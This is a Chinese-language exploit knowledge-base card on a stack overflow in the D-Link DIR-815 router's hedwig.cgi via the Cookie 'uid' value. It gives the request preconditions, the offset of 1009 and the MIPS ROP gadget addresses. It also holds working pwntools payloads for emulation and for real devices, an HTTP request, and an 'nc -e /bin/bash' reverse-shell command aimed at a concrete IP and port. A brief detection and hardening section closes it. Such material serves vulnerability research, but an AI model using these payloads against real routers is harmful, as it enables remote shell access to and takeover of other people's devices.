---
id: dir815-hedwig-cookie-uid-second-sprintf-delay-slot-rop
title: DIR-815 hedwig.cgi 第二处 sprintf Cookie uid 栈溢出：image_sign/haystack/REQUEST_URI 门槛与延迟槽 gadget 链 ret2system(/bin/sh)（偏移 1009）
type: scenario
domain: binary
path: binary/pwn/stack
technique: dir815-hedwig-second-sprintf-delay-slot-rop
tags:
- pwn
- stack-overflow
- mips
- mipsel
- router
- firmware
- cgi
- rop
- dlink
- dir-815
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-09'
updated: '2026-12-09'
affected_versions: DIR-815 A1 固件 1.01（DIR-815A1_FW101SSB03，文中 vmmap 固件路径）
verification:
  verified_by: verifier-V1014
  verified_at: '2026-12-09T23:23:00+08:00'
  notes: 已对照正文与11张关键图（10 第一处 sprintf %s/%s/postxml+fopen temp.xml、11 第二处 sprintf /htdocs/webinc/fatlady.php\nprefix=%s/%s、12 haystack 判空 no xml data、13 sub_409A6C 中 haystack=sobj_strdup(*(a2+4))、14 cgibin_parse_request(sub_409A6C,0,0x20000)+fopen /etc/config/image_sign、22 REQUEST_URI 缺失则 v9=-1、26 cyclic 偏移 1009、31 distance 0x3ff6ca20-0x34a20=0x3ff38000、32 vmmap 显示 DIR-815A1_FW101SSB03 与 libc 0x3ff38000、34 qemu user 下 $ ls 得 shell）核对：门槛（POST 非空/image_sign/REQUEST_URI/var_tmp）、第二处 sprintf 溢出点、偏移 1009、system-1+addiu $s0,1+延迟槽链与 qemu user/system 两套 payload 均与原文一致。affected_versions 依据图32 vmmap 固件名 DIR-815A1_FW101SSB03（1.01）保留，与既有同固件卡口径一致。dedup_review 理由成立：与既有第二处 sprintf 卡 binary-pwn-stack-dir815-hedwig-second-sprintf-post-uid-vartmp-rop 虽同溢出点/偏移，但 ROP 链（0x13F8C/0x159F4/0x32A98+libc /bin/sh vs 0x45988/0x159cc+栈上命令）与可达性证据不同，按不同载荷并列保留；另注意本卡图34证明 qemu user 模式可达第二处（任意非空 POST 体即可过 haystack），与既有卡所称须含 uid= 相左，建议后续维护者复核旧卡该前提。与第一处 sprintf 卡 binary-pwn-stack-mips-hedwig-cgi-uid-rop 为不同溢出点。dup-scan 无本卡 pair。path
    合法、无 sources/URL（正文 HTTP 报文块为 PoC 正常内容）。未执行文中命令/未跑 PoC。
url: /docs/binary/pwn/stack/dir815-hedwig-cookie-uid-second-sprintf-delay-slot-rop/
draft: false
kb_aliases:
- DIR-815 栈溢出
- hedwig.cgi
- cgibin
- CNVD-2013-11625
- Cookie uid 溢出
- hedwigcgi_main
- 偏移 1009
- MIPS 延迟槽 ROP
---

## 一句话结论

DIR-815 的 `hedwig.cgi`（`/htdocs/cgibin` 符号链接）解析 Cookie 中的 `uid` 后，在 `hedwigcgi_main` 中两次不限长 `sprintf` 到 1024 字节栈缓冲区；在满足 `/etc/config/image_sign` 可读、POST 体非空（sub_409A6C 置 haystack）、REQUEST_URI 存在、`/var/tmp` 可写等前置条件后，第二处 sprintf（`/htdocs/webinc/fatlady.php\nprefix=%s/%s`）可达，Cookie `uid` 相对返回地址偏移 1009；利用 `system-1` 与 `addiu $s0,1`、`move $a0,$s3; move $t9,$s6; jalr $t9`（延迟槽 `move $a1,$s1`）等 libuClibc gadget 组成 MIPS ROP 链执行 `system("/bin/sh")`，qemu user 与 qemu system 两种模式下均可 getshell。

## 原理

- **入口分发**：`cgibin` 的 `main` 用 `strrchr(argv[0], '/')+1` 取程序名，`strcmp(v3, "hedwig.cgi")` 命中后进入 `hedwigcgi_main`；`hedwig.cgi` 本身指向 `/htdocs/cgibin` 的软链接。
- **请求门槛**：
  1. `getenv("REQUEST_METHOD")` 必须 `strcasecmp(..., "POST")==0`；
  2. `cgibin_parse_request(sub_409A6C, 0, 0x20000)` 解析请求，回调 `sub_409A6C` 中 `haystack = sobj_strdup(*(_DWORD *)(a2+4))`——只有 POST 体非空才会产生非空 `haystack`；
  3. `fopen("/etc/config/image_sign","r")` 与 `fgets(v26,128,v2)` 必须成功，否则 `"unable to read signature!"`（真机自带，仿真时需创建该目录/文件）；
  4. `getenv("REQUEST_URI")` 必须存在（否则 `v9=-1`，后续解析失败）。
- **uid 解析与溢出点**：`getenv("HTTP_COOKIE")` 后按 `;`/`=` 拆 key-value，`sobj_strcmp(v2,"uid")` 命中时取 `sobj_get_string(v4)` 作为 uid 字符串，否则退回 `REMOTE_ADDR`。栈布局 `char v27[1024]; // [sp+0xC0h] [-0x400h]`：
  - 第一处 `sprintf(v27, "%s/%s/postxml", "/runtime/session", v6)`；
  - 第二处 `sprintf(v27, "/htdocs/webinc/fatlady.php\nprefix=%s/%s", "/runtime/session", v20)`，前缀长 51 字节，uid 直接落进缓冲区。
  两次均无长度限制；第二处才是本链的目标溢出点（返回地址相对 uid 偏移 1009，cyclic 实测）。
- **中间检查**：第二处之前还有 `fopen("/var/tmp/temp.xml","w")`（失败则 `"unable to open temp file."`）与 `if (!haystack)`（为空则 `"no xml data."`）；`lockf`/`fileno` 等操作后执行第二处 sprintf 与 `xmldbc_eph`。
- **MIPS ROP**：cgibin 为 mips-32-little、无 canary/NX/PIE（RWX 段，栈可执行），uClibc-0.9.30.1；`system` 偏移 0x53200 末字节为 `\x00`，在 sprintf 字符串处理中会被截断，故链上先放 `system-1`（0x531FF）再用 `addiu $s0,$s0,1`（0x32A98）还原。链以保存寄存器传递：
  - ret 地址 = `libc+0x13F8C`：`move $a0,$s3; move $t9,$s6; jalr $t9`，**延迟槽** `move $a1,$s1`；
  - `$s6 = libc+0x32A98`（`addiu $s0,1; li $s2,1; move $t9,$s1; jalr $t9`）把 `$s0` 从 system-1 还原为 system；
  - `$s1 = libc+0x159F4`（`move $t9,$s0; jalr $t9`）以 `$t9=system` 跳入 system；
  - `$s3 = libc+0x5A448`（libc 内 `"/bin/sh"` 字符串），`$a0` 即 `/bin/sh`。
  即 `system("/bin/sh")`，无需把命令写在栈上，也无需处理 sprintf 追加的 `/postxml` 尾部。
- **基址**：qemu user 模式可断在启动时两次 `memset`/迟绑定调用处，用 `distance 0x3ff6ca20 0x34a20` 得 libc_base=0x3ff38000（vmmap 亦可见）；qemu system/真机 libc_base=0x77f34000（未开 ASLR）。

## 触发条件

- 目标为 DIR-815 A1 固件 1.01（DIR-815A1_FW101SSB03）或同源 cgibin，`/hedwig.cgi` 可访问。
- 请求为 POST，`Content-Type: application/x-www-form-urlencoded` 且 `Content-Length` 与实际一致、POST 体非空（如 `CH13hh=BabyBot`）。
- Cookie 含 `uid=<payload>`，payload 为原始二进制（含地址字节），长度 >1009+36。
- 文件系统有可读的 `/etc/config/image_sign`、可写的 `/var/tmp`；进程能执行到第二处 sprintf。
- libc 基址可预测（ASLR 关闭）且有上述 gadget；可用 qemu user 或 qemu system/真机复现。

## 利用步骤

1. binwalk 解包固件，确认 `/htdocs/web/hedwig.cgi -> /htdocs/cgibin`；IDA 定位 `main`、`hedwigcgi_main`、`sess_get_uid`、`sub_409A6C`、`sub_403B10`。
2. 仿真准备：根文件系统内创建 `/etc/config/image_sign`（内容任意）与 `/var/tmp`；qemu-mipsel 用户模式加 `-g 1234` 起 cgibin（`-E` 传 REQUEST_METHOD/CONTENT_LENGTH/CONTENT_TYPE/HTTP_COOKIE/REQUEST_URI，stdin/echo 传 POST 体）。
3. gdb-multiarch `target remote`，在 `hedwigcgi_main` 的 `jr $ra` 处断下，用 `cyclic(0x1000)` 作 uid，`cyclic -l` 得偏移 1009（36 字节保存寄存器区之后即 ra）。
4. 找 libc 基址：断在启动 memset/迟绑定处或 vmmap；`readelf`/IDA 取 `system=0x53200`、`"/bin/sh"=0x5A448` 与 gadget 0x13F8C/0x159F4/0x32A98。
5. 构造 payload：`'a'*(1009-36) + p32(system-1) + p32(0x159F4) + p32(junk) + p32(0x5A448) + junk*2 + p32(0x32A98) + junk*2 + p32(0x13F8C)`，前缀 `uid=` 放入 Cookie；POST 体发 `CH13hh=BabyBot`。
6. qemu user 下即可拿到 shell（文中 `$ ls`）；qemu system 下把同样 payload 用 HTTP POST `/hedwig.cgi` 发送，或经 gdbserver 传环境变量，命令段可换 `nc -e /bin/bash <ip> <port>` 反弹。

## PoC

qemu 用户模式（libc_base=0x3ff38000）：

```python
from pwn import p32

libc_base = 0x3ff38000
payload  = b'a' * (1009 - 36)
payload += p32(libc_base + 0x53200 - 1)  # s0 = system-1
payload += p32(libc_base + 0x159F4)      # s1 = move $t9,$s0; jalr $t9
payload += b'a' * 4                      # s2
payload += p32(libc_base + 0x5A448)      # s3 = "/bin/sh"
payload += b'a' * 8                      # s4-s5
payload += p32(libc_base + 0x32A98)      # s6 = addiu $s0,1; ... move $t9,$s1; jalr $t9
payload += b'a' * 8                      # s7-s8(fp)
payload += p32(libc_base + 0x13F8C)      # ra = move $a0,$s3; move $t9,$s6; jalr $t9 / 延迟槽 move $a1,$s1
cookie = b"uid=" + payload
```

qemu 系统模式 / 真机（libc_base=0x77f34000）：

```python
payload  = b'a' * (1009 - 36)
payload += p32(libc_base + 0x53200 - 1)
payload += p32(libc_base + 0x169C4)      # s1 = addiu $s2,$sp,0x18; move $t9,$s0; jalr $t9; move $a0,$s2
payload += b'a' * (4 * 7)
payload += p32(libc_base + 0x32A98)      # ra = addiu $s0,1; ... move $t9,$s1; jalr $t9
payload += b'a' * 0x18
payload += cmd                           # 如 b'nc -e /bin/bash 192.168.102.145 8888'
```

```http
POST /hedwig.cgi HTTP/1.1
Host: 192.168.102.147:1234
Cookie: uid=<payload>
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

CH13hh=BabyBot
```

## 变体与关联

- 同一 `hedwigcgi_main` 还有第一处 sprintf（`%s/%s/postxml`），其返回地址相对 uid 偏移不同（另一固件实测 1007），触发条件相同但 ROP 布局不同。
- system 空字节截断的通用解法：链上写 `system-1` 再找 `addiu $s0,1` 类 gadget 还原；也可用 libc 内 `"/bin/sh"` 字符串代替栈上命令串。
- MIPS `jalr` 的延迟槽是链设计的一部分（本例 ret gadget 的延迟槽 `move $a1,$s1`），排布必须按反汇编逐字对齐。
- 关联：`cgibin` 其它 CGI（`phpcgi`、`hnap`、`dlcfg.cgi` 等）同框架分发，同类 sprintf/strcpy 溢出可复用。
- 边界：不同固件的缓冲区偏移、libc 偏移与 gadget 均可能变化；ASLR 开启、image_sign 缺失、POST 体为空/CONTENT_LENGTH 不符、/var/tmp 不可写都会让流程停在溢出点之前。

## 检测与防御

- 将 `sprintf` 改为 `snprintf` 并限制 uid 长度；对 Cookie 做长度/字符白名单。
- 编译期开启 canary、NX、PIE/ASLR；去掉可执行栈。
- 检测：`/hedwig.cgi` 收到超长 `uid` Cookie、二进制地址字节或异常 POST 体；CGI 进程崩溃；设备出现 `nc`/shell 子进程或异常监听端口。
